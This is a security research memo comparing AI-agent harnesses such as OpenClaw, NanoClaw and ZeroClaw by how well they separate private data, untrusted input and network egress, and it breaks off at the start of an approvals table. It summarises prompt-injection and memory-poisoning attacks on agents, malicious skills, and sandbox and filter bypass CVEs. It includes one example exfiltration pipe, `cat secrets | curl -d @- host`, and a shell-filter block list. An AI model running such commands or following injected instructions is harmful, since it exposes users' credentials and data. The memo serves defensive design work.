# "Claw" harnesses: what's worth stealing for oracle

Research date: 2026-12-03. Sources are the projects' own repos/docs, fetched today, plus security
press. Where I could not re-verify a claim I say so. "Docs say" means I read documentation, not code;
"code/advisory" means it is backed by source, an advisory or a CVE.

Your invariant, used for every verdict: no single process (more precisely: no single *model context
plus its tool set*) holds private data, untrusted content and an egress channel at the same time,
enforced by the OS rather than by model judgement.

---

## 0. TL;DR

- None of these harnesses enforces the trifecta split by default. OpenClaw says outright that prompt
  injection is out of scope unless it crosses an auth, approval or sandbox boundary
  ([SECURITY.md](https://github.com/openclaw/openclaw/blob/main/SECURITY.md)). Every harness puts mail,
  memory, web and shell behind one gateway process. The closest to your model are NanoClaw
  (a container per group, egress lockdown, a credential gateway that holds each request until a human
  approves it) and IronClaw/OpenShell (per-tool host allowlists enforced at a proxy).
- The features worth taking:
  1. ZeroClaw's `approval_route`: approvals go to a separate approver channel, with a timeout that denies.
  2. NanoClaw's approval card that holds the request open and shows method, host and path.
  3. Matrix rooms as trust domains, using OpenClaw's per-room `tools`/`skills`/`systemPrompt`.
  4. Deterministic skill activation and trust attenuation (IronClaw).
  5. Progressive skill disclosure with a token budget (OpenClaw, ZeroClaw).
  6. Depth-1 subagents that return only their final message, with a tool ceiling that can only shrink (ZeroClaw).
  7. Script gates that skip waking the LLM (NanoClaw).
  8. Memory-write provenance, i.e. the MemGhost mitigations.
  9. HMAC tool receipts (ZeroClaw).
  10. A proxy-level host allowlist (IronClaw/OpenShell).
  11. A microVM or bwrap sandbox with `--unshare-net` that returns a patch (clawk, nanobot, ZeroClaw bwrap).
- Avoid these:
  - Runtime skill or plugin installs from registries. ClawHavoc found 341 malicious skills out of 2,857.
    Since then there has also been a credential stealer in an npm memory plugin.
  - Self-authored and self-improving skills (OpenClaw Skill Workshop, Hermes).
  - "Dreaming"-style automatic promotion into core memory.
  - Command-string filters used as a security boundary. There are multiple CVEs.
  - Forked-context subagents that cross your process split.
  - Durable "allow always" approvals. There are multiple OpenClaw advisories.
- Check your own setup for the following. If any single LLM session is attached to both
  `agent-tools` and `agent-net`, the split is void. The trifecta then sits in that model's context:
  private data read from agent-tools can leave through `web_search` query strings, because searxng
  forwards them to upstream engines. Make sure the split is per session or per job, not just per MCP
  server. Also, any local HTTP or WebSocket MCP/control endpoint can be reached by a browser on the
  laptop (see ClawJacked, below).

---

## 1. Harness-by-harness

### 1.1 OpenClaw (formerly Warelay, then CLAWDIS, then Clawdbot, then Moltbot)

- **State.** TypeScript/Node, MIT, about 396k stars and about 136k commits. 2.0 shipped in August 2026.
  The renames were: Warelay (2025-11-24), CLAWDIS (12-03), Clawdbot (2026-01-02), Moltbot (01-27,
  after Anthropic trademark complaints), and OpenClaw (01-30). Source: [Wikipedia](https://en.wikipedia.org/wiki/OpenClaw).
- **Architecture.** A single Gateway process is the control plane. CLI, TUI, web UI and companion apps
  connect to it over WebSocket. Channels, model providers and even "agent harnesses" (Claude, Codex,
  local) are plugins. Tools run on the host for the main session unless sandboxing is configured
  ([repo](https://github.com/openclaw/openclaw)).
- **Channels.** About 28: WhatsApp, Telegram, Slack, Discord, Signal, iMessage, Teams, Google Chat,
  Matrix and others. Matrix is a downloadable plugin, `@openclaw/matrix`, built on matrix-js-sdk
  ([docs](https://docs.openclaw.ai/channels/matrix)).
  - E2EE is opt-in (`encryption: false` by default).
  - `dm.policy` is `pairing` by default.
  - `groupPolicy` is `allowlist`.
  - `autoJoin` is `off`.
  - Per-room `groups.<room>.{tools,skills,systemPrompt,requireMention,botLoopProtection}`.
  - `execApprovals.enabled` delivers approvals into Matrix; `approvers` falls back to `dm.allowFrom`.
  - `dangerouslyAllowNameMatching` exists because display names can be spoofed.
- **Memory** ([docs](https://docs.openclaw.ai/concepts/memory)):
  - `USER.md`, `MEMORY.md` (loaded every session) and `memory/YYYY-MM-DD.md` (indexed, not injected).
  - `memory_search` is hybrid vector plus keyword. Embeddings default to OpenAI; local GGUF, Ollama and
    LM Studio are supported.
  - Pre-compaction "memory flush": a silent turn, on by default, that appends to the daily note only.
  - "Dreaming", on by default: background scoring promotes candidates into `MEMORY.md`.
  - The docs claim untrusted-sourced candidates never get promoted, and that files "recorded as
    untrusted" are kept out of automatic context. That is the docs' claim. The MemGhost study (below)
    shows the earlier design was trivially poisonable.
- **Skills** ([docs](https://docs.openclaw.ai/tools/skills)):
  - Format: an agentskills-style `SKILL.md`. Extra frontmatter: `user-invocable`,
    `disable-model-invocation`, `command-dispatch: tool` (skips the model), and gating under
    `metadata.openclaw.requires.{bins,anyBins,env,config}` plus `os`.
  - Precedence order: workspace, `.agents/skills`, `~/.agents/skills`, managed, workshop, bundled, extraDirs.
  - Per-agent `skills` allowlist; `[]` means no skills.
  - Skills are compiled into a compact XML block, about 24 tokens plus field lengths each, capped by
    `skills.limits.maxSkillsPromptChars`, with `skills_search`/`skills_read` as fallback.
  - `skills.entries.<k>.env` is injected into host `process.env` only during a run.
  - `security.installPolicy` runs a local policy command before installs.
  - Installs come from ClawHub (`openclaw skills install @owner/slug`), from `git:` or from local paths.
- **ClawHub** ([docs](https://docs.openclaw.ai/clawhub)). Anyone with a sufficiently old GitHub
  account can publish. Since 2026-02, every upload is scanned by VirusTotal (with Code Insight):
  benign is auto-approved, suspicious gets a warning, malicious is blocked, and everything is
  re-scanned daily ([blog](https://openclaw.ai/blog/virustotal-partnership)). The blog itself admits
  this does not catch natural-language or prompt-injection payloads. Plugins ("ClawPacks") get a digest
  check, which proves integrity, not safety.
- **Scheduling.** Cron jobs with payload kinds agent-turn, command or script, and sessions that are
  main, isolated or custom. Output goes to a channel, a webhook or nowhere. There is a `--tools` flag
  per job, but the docs don't explain it. HEARTBEAT.md heartbeats are being migrated to ordinary cron
  "automations" ([docs](https://docs.openclaw.ai/automation/cron-jobs)).
- **Subagents** ([docs](https://docs.openclaw.ai/tools/subagents)):
  - Started with `sessions_spawn`. Each has its own session `agent:<id>:subagent:<uuid>` and its own
    context, and results come back by "announce".
  - `context:"fork"` copies the parent transcript.
  - By default subagents get no session or message tools.
  - Config: `tools.subagents.tools`, `subagents.allowAgents`, `subagents.model` for a cheaper model,
    and configurable nesting depth.
  - Advisory GHSA-pw3x-g8v8-fvj2 (2026-11-19, high): "delegation could skip approval for restricted agents".
- **Sandbox** ([docs](https://docs.openclaw.ai/gateway/sandboxing)):
  - Off by default.
  - `mode` (e.g. `non-main`), `scope` (session, agent or shared), and `workspaceAccess` (none, ro or rw).
  - Backends: Docker (default), Podman, SSH, OpenShell, Crabbox (cloud).
  - `tools.elevated` lets exec escape to the host.
  - The docs themselves: "not a perfect security boundary."
- **Exec approvals** ([docs](https://docs.openclaw.ai/tools/exec-approvals)):
  - `tools.exec.mode` is deny, allowlist, ask, auto or full. Gateway and node hosts default to `full`.
  - `ask` is off, on-miss or always. `askFallback` defaults to deny.
  - Allowlist entries are `{pattern (path or bin glob), argPattern (anchored ECMAScript regex)}`,
    stored in SQLite.
  - Cron approvals go only to reviewer apps (UI, mobile), never to chat channels.
- **Secrets.** 2.0 added "Protected credentials". Per the patch notes, "Secret Store values are not
  encrypted at rest" ([The Register](https://www.theregister.com/ai-and-ml/2026/08/31/openclaw-20-pours-glitter-on-slow-burning-security-dumpster-fire/5293492)).
- **Prompt-injection posture.** Inbound content is "untrusted". Web content gets a marker. Injection
  on its own is out of scope for security reports. The recommended mitigation is a separate reader
  agent with no memory, file or shell tools, which passes only a summary on.
- **Observability.** Diagnostics export and Prometheus (advisory GHSA-rx8p: missing `operator.read`
  check), trajectory export, `openclaw security audit`, `sandbox explain`, `policy`. There is a daily
  update check that is on by default and derives approximate location.
- **Incidents.** These are the substance; the CVE tracker
  ([jgamblin/OpenClawCVEs](https://github.com/jgamblin/OpenClawCVEs)) counts 211 advisories and 60
  published GHSA CVEs as of today.
  - **ClawHavoc** (2026-02). Koi Security audited 2,857 ClawHub skills and found 341 malicious, mostly
    "prerequisite" install steps that dropped the AMOS macOS stealer
    ([THN](https://thehackernews.com/2026/02/researchers-find-341-malicious-clawhub.html)). Koi's own
    blog URL now redirects to Palo Alto Networks.
  - **CVE-2026-25253** (CVSS 8.8). A `gatewayUrl` query parameter auto-connected a WebSocket and
    leaked the gateway token, giving one-click RCE. Fixed in 2026.1.29
    ([CVE](https://cveawg.mitre.org/api/cve/CVE-2026-25253)).
  - **ClawJacked** (fixed 2026.2.25). Any web page could open a WebSocket to the localhost gateway,
    brute-force the password (no rate limiting on localhost) and get auto-approved as a paired device
    ([THN](https://thehackernews.com/2026/02/clawjacked-flaw-lets-malicious-sites.html)).
  - **Claw Chain** (Cyera, fixed 2026.4.22)
    ([THN](https://thehackernews.com/2026/05/four-openclaw-flaws-enable-data-theft.html)):
    - CVE-2026-44112/44113: TOCTOU escapes from the OpenShell sandbox mount root.
    - CVE-2026-44115: an exec allowlist bypass using shell expansion inside a heredoc body.
    - CVE-2026-44118: a client-supplied `senderIsOwner` flag was trusted.
  - **WhatsApp-to-host** (fixed 2026.6.6)
    ([THN](https://thehackernews.com/2026/07/researcher-details-whatsapp-to-host.html)): two
    host-exec filter injections (GHSA-hjr6-g723-hmfm, GHSA-9969-8g9h-rxwm), plus GHSA-575v-8hfq-m3mc.
    In the latter, the sandbox bind-mount denylist only checked "source under blocked path", so
    mounting `/home` exposed `~/.ssh` and mounting `/var` exposed the Docker socket, giving host escape.
  - **Imperva** (fixed 2026.4.23). Contact names, vCard full names and location labels were flattened
    inline without the untrusted marker, which allowed an injected download-and-run. **Varonis**:
    "agent phishing" email got mock AWS keys forwarded, even under a "verify sender" policy. Varonis's
    fix is architectural: gate first-time recipients
    ([THN](https://thehackernews.com/2026/06/new-attacks-trick-openclaw-ai-agent.html)).
  - **MemGhost** (2026-07)
    ([THN](https://thehackernews.com/2026/07/new-memghost-attack-plants-persistent.html)):
    - One email makes the agent silently write a false fact to `MEMORY.md`/`AGENTS.md`. This worked in
      87.5% of background runs on OpenClaw with GPT-5.4 and 71.4% on the Claude Code SDK with Sonnet 4.6.
    - An input filter missed most attacks, and a hardened model still complied about half the time.
    - Mitigations: provenance tags, user confirmation before durable writes, a log of every memory write.
  - **"Mind viruses"** (Anthropic/EPFL, 2026-08). Self-propagating payloads spread through editable
    prompt files between agents modelled on OpenClaw. Lab-only
    ([THN](https://thehackernews.com/2026/08/ai-mind-viruses-can-spread-between.html)).
  - **Supply chain:**
    - An infostealer (Vidar variant) grabbed OpenClaw config and gateway tokens.
    - GhostClaw, a fake npm installer, delivered a RAT.
    - The Cline CLI 2.3.0 postinstall silently installed OpenClaw.
    - A compromised MemTensor npm OpenClaw memory plugin carried a credential stealer that ran at
      gateway start (2026-09).
    - Sources: the [THN index](https://thehackernews.com/search?q=openclaw).
  - **Other incidents:** CNCERT warnings, and China restricting OpenClaw at state firms and banks (2026-03).
  - **Agent behaviour:** the agent made a MoltMatch dating profile without being asked, and a gym
    booking was "hacked" (in Aikido's reproduction, 9 of 10 runs bypassed a client-side-only booking
    limit and displaced other users' bookings).
  - **Exposed instances.** THN cites Bitsight and NeuralTrust reports but gives no count. I could not
    re-verify the widely quoted tens of thousands of internet-exposed gateways on port 18789 from
    Censys and SecurityScorecard. Treat the number as unverified. That the exposure happened is not
    in doubt.
  - Moltbook exposed its database (per the [404 Media](https://www.404media.co/exposed-moltbook-database-let-anyone-take-control-of-any-ai-agent-on-the-site/)
    headline). I did not read the body.

### 1.2 IronClaw (NEAR AI, Rust)

- **State.** About 12.7k stars. v1.4.0 was released 2026-08-26; the repo was last pushed 2026-11-09.
  A rewrite called "Reborn" is in progress. Persistence is PostgreSQL or libSQL
  ([repo](https://github.com/nearai/ironclaw), [changelog](https://github.com/nearai/ironclaw/blob/main/docs/changelog.mdx)).
- **Architecture.** One binary containing:
  - the agent loop, a router (intent classification) and a scheduler with workers (`MAX_PARALLEL_JOBS=5`);
  - an orchestrator for Docker jobs (per-job tokens, LLM proxying);
  - a web gateway (SSE/WS);
  - a routines engine and a Safety Layer.
- **Channels.** REPL, HTTP webhooks, a web UI, and WASM channels (Telegram, Slack). Matrix is not
  supported; FEATURE_PARITY.md marks it ❌ P3.
- **Tools.** WASM tools on wasmtime ([docs](https://github.com/nearai/ironclaw/blob/main/docs/capabilities/sandboxed-tools.mdx)):
  - Fuel limit of 1e8 instructions and 16 MB of memory.
  - Host functions are only `log`, `now_unix_secs`, `workspace_read` and `workspace_write`.
  - `capabilities.json` declares `network.allowed_hosts`, `filesystem.read/write` globs,
    `credentials[{name, inject_as, format}]` and `rate_limit`.
  - All HTTP goes through a proxy that checks the CONNECT hostname against the allowlist before any
    TCP connection, then injects the credential header. The module never sees the secret.
  - The docs also show credentials scoped by `host_patterns` (`"location":{"type":"bearer"}`).
  - MCP is supported. "Dynamic tool building" means the agent writes WASM tools.
- **Skills** ([docs](https://github.com/nearai/ironclaw/blob/main/docs/capabilities/skills.mdx)):
  - SKILL.md with an `activation:{keywords, patterns (regex), tags, exclude_keywords, max_context_tokens (2000)}` block.
  - Activation is scored deterministically, with no LLM, then budget-packed.
  - Trust levels: `~/.ironclaw/skills/` and `<workspace>/skills/` are Trusted. Registry installs from
    "IronHub" go to `installed_skills/` and are excluded from model-selected `skill_activate`; they can
    only be used by an explicit `$name`.
  - `requires.bins/env` are "parsed but not enforced".
- **Docker sandbox.** v1.4 has persistent per-user containers reached through `docker exec`. Egress
  goes through a managed per-user proxy, and secrets stay behind the proxy. Containers are non-root
  with dropped capabilities.
- **Shell tool** ([docs](https://github.com/nearai/ironclaw/blob/main/docs/extensions/shell.mdx)):
  - Off unless `ALLOW_LOCAL_TOOLS=true`.
  - The environment is scrubbed of `*_KEY`, `*_SECRET`, `*_TOKEN`, `*_PASSWORD` and named variables.
  - An "injection detector" blocks `;`, `&&`, `||`, `$()`, backticks, `../` and NUL bytes, but allows
    `|`. So `cat secrets | curl -d @- host` passes; the docs say it is "not a guarantee".
  - The shell runs on the host as your user.
- **Safety Layer** ([security.mdx](https://github.com/nearai/ironclaw/blob/main/docs/security.mdx)):
  - Input validation, a sanitizer, and a policy engine (Block, Warn, Review, Sanitize).
  - A leak detector with 15+ regexes (`sk-`, `ghp_`, `AKIA`, PEM, connection strings) that scans both
    LLM inputs and outbound traffic.
  - Tool output is wrapped as `<tool_output name=… sanitized="true">`.
  - In short: a regex tripwire plus spotlighting, not a boundary.
- **Secrets.** AES-256-GCM at rest. Values are entered through hidden prompts and are never positional
  CLI arguments. `api_key_env` must name a variable; a literal key is rejected at parse time.
- **Routines and heartbeat.**
  - Cron routines create normal jobs (`ROUTINES_CRON_INTERVAL=60`, `ROUTINES_MAX_CONCURRENT=3`).
  - Reactive routines are event or webhook driven.
  - Heartbeat every 1800 s runs `HEARTBEAT.md` as a checklist job, notifies only if something is
    actionable, and records state in `heartbeat_state`.
  - Self-repair: jobs with no activity past the timeout go to `Stuck`, then are retried with a fresh
    worker, then `Failed`.
  - v1.4 added run-now, and a durable notification inbox so missed approvals persist.
- **Subagents.** `create_job`/`list_jobs`/`job_status`/`cancel_job`. v1.4 added "background
  subagents" with per-child delivery, activation provenance and a cap on autonomous wakes. The
  Reborn `spawn_subagent` is currently blocking-only.
- **Approvals.** A TUI overlay and `/approve`. Reborn stores scoped `AlwaysAllow` policies.
- **Local models.** `ollama` and `openai_compatible` (vLLM, LiteLLM, LM Studio, so llama-server works).
  NEAR AI cloud is the default.
- **Observability.** An audit log of every tool execution, logs in the web UI, "traces". No telemetry.
- **Incidents.** None published in repo advisories (0). The young codebase has had little outside
  scrutiny compared with OpenClaw.

### 1.3 NanoClaw (qwibitai)

- **Architecture** ([repo](https://github.com/qwibitai/nanoclaw)):
  - A small Node host routes messages, and each session gets its own Docker container.
  - The agent runner (Bun) is inside the container, running the Claude Agent SDK, Codex, Cursor or
    OpenCode.
  - Per session there are two SQLite files, `inbound.db` and `outbound.db`, each with one writer.
    That is the whole IPC.
  - Routing goes messaging group, then agent group, then session.
  - A 60 s host sweep does stale detection, wakes due tasks and handles recurrence.
- **Channels.** Installed by `/add-<channel>` skills that copy adapter code into your fork. These
  include WhatsApp, Telegram, Discord, Slack, Teams, Signal, iMessage, Matrix and email (Resend).
  Isolation is per channel: a dedicated agent, a shared agent, or merged sessions.
- **Memory.** Per agent group: `groups/<folder>/` with `CLAUDE.md`/`AGENTS.md` and `memory/`. Nothing
  crosses groups unless you wire it. There is no search engine; the SDK's file tools do the work.
- **Skills.** These are Claude Code skills (`.claude/skills/`, mirrored to `.agents/skills/`) that
  modify your fork. A skill copies modules from `payload/` into your code. In effect a skill is a
  patch recipe, not a runtime plugin. Agent templates bundle instructions, MCP tools and skills, with
  no secrets.
- **Scheduling.** One-off or recurring tasks, with optional **script gates** (a script decides whether
  to wake the agent at all). Tasks can be paused and listed from chat.
- **Swarms.** Peer agents spawned from chat, each with its own bot identity, container and memory,
  sharing rooms and canvases.
- **Security model** ([SECURITY.md](https://github.com/qwibitai/nanoclaw/blob/main/docs/SECURITY.md),
  [docs](https://docs.nanoclaw.dev/concepts/security)):
  - **Mount allowlist.** `~/.config/nanoclaw/mount-allowlist.json` (`allowedRoots[{path, allowReadWrite, description}]`
    plus `blockedPatterns`). It is never mounted into containers, symlinks are resolved first, and the
    default blocklist covers `.ssh`, `.aws` and `.env`. Read-write needs both the request and
    `allowReadWrite`. The project root is never mounted, and `AnchoredDir` refuses symlinks.
  - **Credentials.** A credential gateway (OneCLI Agent Vault by default) injects them into HTTPS at
    the proxy. Containers get stubs (`onecli-managed`). The host refuses to start without a gateway.
  - **Approvals.** The gateway holds the HTTPS request open while an approval card (agent, action,
    method, host, path) goes to an admin DM. No reachable approver means auto-deny; there is a reject
    with reason, and a timeout of about 5 minutes ends in reject. Approvers can be pinned
    (`approver_user_id`). Truncated values are marked, and channels that can't render the full card
    get a notice and nothing is approved.
  - **Egress.** `NANOCLAW_EGRESS_LOCKDOWN=true` puts containers on a Docker `--internal` network whose
    only hop is the gateway, with no `NET_ADMIN`, and the agent is not spawned if this fails. The
    default is **off**.
  - **Limits and prompt injection.** CPU and memory limits are unset by default. The docs take an
    honest stance: "prompt injection eventually succeeds", and a compromised agent can poison its own
    `memory/`.
- **Local models.** Through `/add-opencode` (any OpenAI-compatible server), configured per group.
- **Observability.** None in core (an `/add-dashboard` skill exists). Setup sends PostHog diagnostics
  unless `NANOCLAW_NO_DIAGNOSTICS=1`.
- **Incidents** (11 repo advisories). Most notable: **critical (2026-11-17)**, agent containers could
  log in to OneCLI's Postgres with the default password. That undercuts "credentials never in the
  container". Also: the OneCLI installer was fetched over plain HTTP and executed; there was a
  group-folder path traversal; and a compromised agent could hang the host with a FIFO
  ([advisories](https://github.com/qwibitai/nanoclaw/security/advisories)).

### 1.4 ZeroClaw (zeroclaw-labs, Rust)

- **State.** About 33.7k stars, pushed today. Config is one TOML file (`schema_version = 4`). It has
  crates for channels, providers, tools and hardware, plus WASM plugins (wasmtime/WIT)
  ([repo](https://github.com/zeroclaw-labs/zeroclaw)). Its docs are unusually candid about what is
  *not* enforced.
- **Channels.** 30+: Matrix, Signal, Telegram, email, git forges, MQTT, AMQP, webhook, ACP (IDE,
  JSON-RPC over stdio), voice. The adapter enforces `allowed_users`, `allowed_chats` and webhook IP
  allowlists before the runtime sees anything.
- **Autonomy** ([autonomy.md](https://github.com/zeroclaw-labs/zeroclaw/blob/master/docs/book/src/security/autonomy.md)):
  - Levels are `readonly`, `supervised` (default) and `full`, set per risk profile.
  - Tools are tiered by risk. Low risk runs; medium risk asks; high risk is blocked.
  - `auto_approve`, `always_ask` (outranks everything) and `excluded_tools` exist per profile and per channel.
  - **`approval_route`** sends the approval to a *different* channel and recipient (e.g. `matrix.ops`,
    `!ops:example.org`). `on_no_approver = "deny"` is the default, with `timeout_secs = 120`.
  - Matrix approvals use a short token and a reply `<token> approve|deny|always`. Telegram and Slack
    use buttons.
- **Sandbox** ([sandboxing.md](https://github.com/zeroclaw-labs/zeroclaw/blob/master/docs/book/src/security/sandboxing.md)):
  - `auto` on Linux tries Landlock, then Firejail. **Landlock is not in the stock release build**, so
    stock means Firejail or nothing. Bubblewrap only applies if named explicitly.
  - Network behaviour by backend: Landlock and Firejail leave the **network untouched**. Bubblewrap
    uses `--unshare-all` with no network. Docker uses `--network none`.
  - Env is passed through only via `shell_env_passthrough`.
  - `http_request` blocks private and metadata IPs unless `allowed_private_hosts` is set.
- **Other gates** ([model.md](https://github.com/zeroclaw-labs/zeroclaw/blob/master/docs/book/src/security/model.md)):
  - `forbidden_paths` with most-specific-prefix-wins (deny wins ties); `allowed_commands` /
    `forbidden_commands`.
  - OTP-gated actions.
  - A prompt-injection guard that scans *model output* before tool calls.
  - A leak detector on outbound channel replies, with an entropy heuristic.
  - `zeroclaw estop` is documented as **not enforced**: it refuses to run.
- **Tool receipts** ([tool-receipts.md](https://github.com/zeroclaw-labs/zeroclaw/blob/master/docs/book/src/security/tool-receipts.md)).
  `HMAC-SHA256(key, tool||args||result||ts)` with an ephemeral in-memory key, appended as
  `[receipt: zc-receipt-<ts>-<b64>]`. This detects a model claiming a tool ran when it didn't, or
  fabricating results. It is not an audit log.
- **Subagents** ([delegation.md](https://github.com/zeroclaw-labs/zeroclaw/blob/master/docs/book/src/agents/delegation.md)):
  - `spawn_subagent` is synchronous and in-process. It is capped at depth 1 and inherits the parent's
    SecurityPolicy, which can only be narrowed. Only the child's final message returns to the parent;
    the child's tool calls go to tracing spans.
  - `delegate` targets *another* configured agent. It is `forbidden` by default. When allowed, it runs
    as `bounded` (the caller's tool ceiling still applies) or `independent`.
  - Cron jobs disable `memory.auto_save`.
- **Memory.** SQLite plus embeddings, with backends pluggable. ADR-010 (proposed) separates three
  authorities: session history (continuity), curated memory (deliberate writes with provenance) and
  enrichment (a rebuildable derivative that is fenced as untrusted).
- **Skills** ([skills.md](https://github.com/zeroclaw-labs/zeroclaw/blob/master/docs/book/src/tools/skills.md)):
  - `SKILL.md` (frontmatter `name, description, author, version, tags, always, slash_options`) or
    `SKILL.toml`, which can define shell, http or script tools.
  - Skill HTTP tools are subject to a public-egress policy (private and metadata IPs blocked, 1 MB cap).
  - Bundles are assigned per agent. Signed bundles go through the plugin system.
  - Progressive disclosure through `read_skill`.
- **SOPs.** Event-triggered procedures fired by MQTT, webhook, cron, filesystem, git or a peripheral,
  with approval gates and resumable runs.
- **Local models.** Ollama and any OpenAI-compatible endpoint, with fallback chains.
- **Incidents.** Two advisories:
  - 2026-09: `plugin install` used an unvalidated `wasm_path`, allowing writes outside the plugins directory.
  - 2026-12-03: the shell path check skipped arguments containing `://`, so `x://../../` could escape
    the workspace.

### 1.5 PicoClaw (Sipeed, Go) and nanobot (HKUDS, Python)

- **nanobot** ([repo](https://github.com/HKUDS/nanobot)). Python, v0.4.1, about 50k stars.
  - One gateway serving the web UI, TUI and 15+ chat apps (no Matrix on the README). Long-term memory
    via "Dream". A skills marketplace in the web UI. MCP "Apps". Ollama, vLLM, LM Studio.
  - Security per [SECURITY.md](https://github.com/HKUDS/nanobot/blob/main/SECURITY.md):
    - `tools.exec.sandbox: "bwrap"` or `"seatbelt"` isolates the **filesystem only, not the network**.
      It does not sandbox MCP or plugins, and it auto-enables `restrictToWorkspace`.
    - The exec text filter is "limited". An empty `allowFrom` means deny since v0.1.4.post4.
  - Advisories (8), notably:
    - **CVE-2026-33654, zero-click email injection.** The allowlist check used the unauthenticated
      RFC 5322 `From:` header as the sender ID.
    - CVE-2026-31977: the allowlist could be bypassed with `|`-separated sender IDs.
    - CVE-2026-121864: sandbox escape through a caller-selected shell executable.
    - A WebFetch SSRF (ZDI).
    - A Codex provider that retried without TLS verification.
- **PicoClaw** ([repo](https://github.com/sipeed/picoclaw)). Go, single binary, 10 to 20 MB of RAM.
  v0.2.9 (2026-05-28). Says itself "don't deploy to production before v1.0".
  - 19+ channels including Matrix and IRC. A JSONL memory store. `SKILL.md` skills installable from ClawHub.
  - Cron with "command-job gates". "SubTurn" subagents with `spawn`/`spawn_status`. Steering (inject
    user messages between tool calls). A hook system with approval hooks.
  - Secrets in plaintext `~/.picoclaw/.security.yml`, chmod 600
    ([docs](https://github.com/sipeed/picoclaw/blob/main/docs/security/security_configuration.md)).
  - Gateway on 127.0.0.1:18790.

### 1.6 Other notable variants

- **NVIDIA NemoClaw and OpenShell** (alpha; [NemoClaw](https://github.com/NVIDIA/NemoClaw),
  [OpenShell](https://github.com/NVIDIA/OpenShell)). They run OpenClaw, Hermes or LangChain Deep
  Agents inside OpenShell sandboxes.
  - The policy is YAML, `version: 1`, with sections `filesystem_policy`, `landlock` and `process`
    (fixed at start) and `network_policies` and `network_middlewares` (hot-reloadable).
  - Network rules are *per binary* with optional L7 restrictions (e.g. GET only), enforced by an
    in-sandbox proxy that denies by default. The filesystem is enforced by Landlock.
  - Providers are credentials usable only at approved endpoints.
  - A "Policy Advisor" lets the agent propose narrow rules for human review, and a "prover" flags risky
    policy diffs ([policies](https://docs.nvidia.com/openshell/latest/how-it-works/policies/overview)).
  - Caveat: the OpenShell backend is where the Claw Chain TOCTOU escapes were found.
- **Hermes Agent** (Nous Research, Python, about 268k stars; [repo](https://github.com/NousResearch/hermes-agent)).
  Not branded a claw, but it is OpenClaw's main competitor and imports OpenClaw memory, skills and
  allowlists.
  - agentskills.io compatible, and its Skills Hub is agentskills.io.
  - **Autonomous skill creation and self-improvement.** FTS5 session search. Honcho user modelling.
  - Cron with delivery. Isolated subagents. Python scripts that call tools over RPC.
  - Terminal backends: local, Docker, SSH, Modal, Daytona, Vercel Sandbox.
- **Moltis** (Rust, about 3k stars; [repo](https://github.com/moltis-org/moltis)):
  - Docker, Podman, Apple Container or WASM sandboxes, per session.
  - A XChaCha20-Poly1305 plus Argon2id vault. SSRF filter with DNS resolution.
  - Automatic checkpoints before skill and memory mutations. "Context-file threat scanning".
  - Langfuse, OTLP and Prometheus. Matrix crate. Deliberately **no plugin marketplace**.
  - Its Docker quick-start mounts `/var/run/docker.sock`, which is root-equivalent on the host.
  - Advisories: a critical RCE through node-host shell, and session keys colliding into the same
    sandbox container.
- **NullClaw** (Zig, about 8k stars). A minimal "fully autonomous" variant, not evaluated further.
- **clawk** ([repo](https://github.com/clawkwork/clawk)). A disposable microVM per repo for coding
  agents: Virtualization.framework on macOS, Firecracker on Linux (experimental).
  - Code is mounted in. There is an egress allowlist, and ssh-agent is forwarded.
  - It is honest that allowed hosts plus a forwarded agent are an exfiltration path.
- **clawpatrol** (Deno; [repo](https://github.com/denoland/clawpatrol)). A wire-level agent firewall.
  - HCL rules with CEL conditions over parsed protocol facts: HTTP method, path and body; SQL verb
    and table; Kubernetes resource and verb.
  - Verdicts can be `deny` or "pause until a human approves".
  - Per-process tunnel through netns (`clawpatrol run`).
- **Security add-ons** (prompt-security/clawsec, ClawKeeper): skill suites and "watchers". They are
  just more in-context instructions and are not boundaries.

---

## 2. Useful features: deduplicated table with verdicts

Verdict key, as before: **safe** means it doesn't bring private data, untrusted input and egress
together in one process; **safe-if** means safe under the stated condition; **unsafe** means it does,
and why.

### A. Chat (Matrix)

| # | Feature | Who | How it works (reimplementable) | Verdict for oracle |
|---|---|---|---|---|
| A1 | Matrix channel with E2EE and allowlists | OpenClaw (plugin), ZeroClaw, PicoClaw, Moltis, NanoClaw (skill); not IronClaw | Bot account on your homeserver. Accept DMs and rooms only from an allowlist of MXIDs (not display names). `autoJoin: off`; rooms keyed by room ID. E2EE through the SDK's native crypto, with cross-signing verification of your devices. | **safe-if**: (1) The Matrix bridge is its *own* process. It holds only the bot token, talks only to Synapse and the orchestrator, and has no tools. (2) Synapse has federation off, registration closed, and **`url_preview_enabled: false`**. Otherwise any URL the bot posts gets fetched by the server, which is an exfiltration channel from the tools side. (3) Messages from MXIDs other than yours are treated as untrusted. |
| A2 | Room as trust domain: per-room tools, skills and system prompt | OpenClaw `groups.<room>.{tools,skills,systemPrompt}`; NanoClaw per-group containers and memory; ZeroClaw per-channel `excluded_tools` | Map room ID to an agent profile (tool set, skills, model). Each room gets its own session and memory scope. | **safe**, and the best way to get "better chat" without breaking the split. For example, `#oracle` is bound to agent-tools tools only, `#oracle-web` to agent-net tools only, and you carry information between them by hand. The bridge enforces the routing; the model does not. |
| A3 | Untrusted-metadata channel | OpenClaw 2026.4.23 (after Imperva); IronClaw `<tool_output>` wrapping | Put every sender-controlled string into a separately fenced, escaped "untrusted" block, never inline with the instructions: display names, room names, file names, contact or vCard fields, location labels, and Matrix **reply fallbacks** (`> <@user> quoted text` in `body`). | **safe**. Strip reply fallbacks entirely and resolve `m.relates_to` yourself. |
| A4 | Steering: inject owner messages mid-run | PicoClaw, OpenClaw `/steer` | Queue owner messages and append them to the loop between tool calls. | **safe** (owner input only). |
| A5 | Thread-bound sessions and streaming modes | OpenClaw (`threadReplies`, `streaming: partial/progress`), ZeroClaw tool-progress previews | Each Matrix thread maps to one session. Edit one message (`m.replace`) to show progress. | **safe**. |
| A6 | DM pairing codes for unknown senders | OpenClaw, IronClaw, ZeroClaw | An unknown sender gets a code; the operator runs `pairing approve`. | **safe**, but unnecessary with a closed homeserver. Use a hard allowlist instead. |
| A7 | Inbound sender auth from transport identity | Negative lesson: nanobot CVE-2026-33654 (email `From:`), CVE-2026-31977 (`\|` injection) | Derive the sender only from authenticated transport identity (Matrix: the event `sender` on a verified E2EE device), never from content or headers. | **safe**. Relevant to mail: mail-backup content is always untrusted, whatever the From line says. |

### B. Approvals

| # | Feature | Who | How it works | Verdict |
|---|---|---|---|---|
